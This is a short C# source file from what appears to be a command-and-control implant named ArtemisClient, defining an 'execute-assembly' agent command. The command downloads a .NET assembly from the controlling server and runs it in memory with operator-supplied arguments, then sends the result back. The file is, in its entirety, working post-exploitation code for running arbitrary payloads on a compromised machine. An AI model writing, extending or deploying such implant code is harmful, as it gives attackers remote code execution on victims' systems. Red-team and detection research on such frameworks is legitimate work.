using ArtemisClient.API;
using ArtemisClient.Common;
using ArtemisClient.Models;

namespace ArtemisClient.Commands;

public class ExecuteAssembly : AgentCommand
{
    public override string Name => "execute-assembly";

    public override TaskResponse Execute(AgentTask task)
    {
        string result;
        try
        {
            var bytes = ApiClient.GetFile(task.Arguments[0]);
            var args = task.Arguments.Skip(1).ToArray();
            result = Internal.Execute.ExecuteAssembly(bytes.Result, args);
        }
        catch (Exception e)
        {
            result = "Exception: " + e.StackTrace;
        }
        return Responses.TaskResponse(task.Id, result);
    }
}